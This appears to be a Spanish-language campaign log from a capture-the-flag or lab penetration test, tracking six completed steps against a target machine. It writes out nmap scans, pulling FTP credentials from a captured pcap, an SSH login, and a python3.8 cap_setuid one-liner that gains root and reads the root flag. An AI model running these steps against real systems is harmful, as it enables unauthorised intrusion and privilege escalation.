# INTENTS

Estados: OPEN | DONE | DROPPED. Una por iteración.

| ID | estado | sources | accion | cmd | effect | gate | alineacion | creada |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| I-001 | DONE | F-001 | barrido TCP completo del target | nmap -p- --min-rate 2000 -T4 -n -Pn -oN loot/nmap-alltcp.txt <target-ip> | puertos abiertos VERIFIED | no | descubrir superficie para F2 | 2026-11-27T05:37:00Z |
| I-002 | DONE | F-002 | versiones y scripts default en 21,22,80 | nmap -sV -sC -p21,22,80 -n -Pn -oN loot/nmap-services.txt <target-ip> | versiones y banners VERIFIED | no | identificar software para F3 | 2026-11-27T05:38:00Z |
| I-003 | DONE | F-003 | analizar dashboard /capture y pcap para credenciales FTP | curl /ip /netstat /capture; análisis pcap | F-004 | no | F2 | 2026-11-27 |
| I-004 | DONE | F-004 | login SSH como <redacted> y leer user.txt | ssh <redacted>@<IP>; id; cat user.txt | F-005 | no | F5 | 2026-11-27 |
| I-005 | DONE | F-005 | privesc python3.8 cap_setuid | python3.8 -c 'import os; os.setuid(0); os.system("id; cat /root/root.txt")' | F-006 | no | F6 | 2026-11-27 |
| I-006 | DONE | F-005,F-006 | cierre de campaña | FINDINGS.md | completitud | no | F9 | 2026-11-27 |
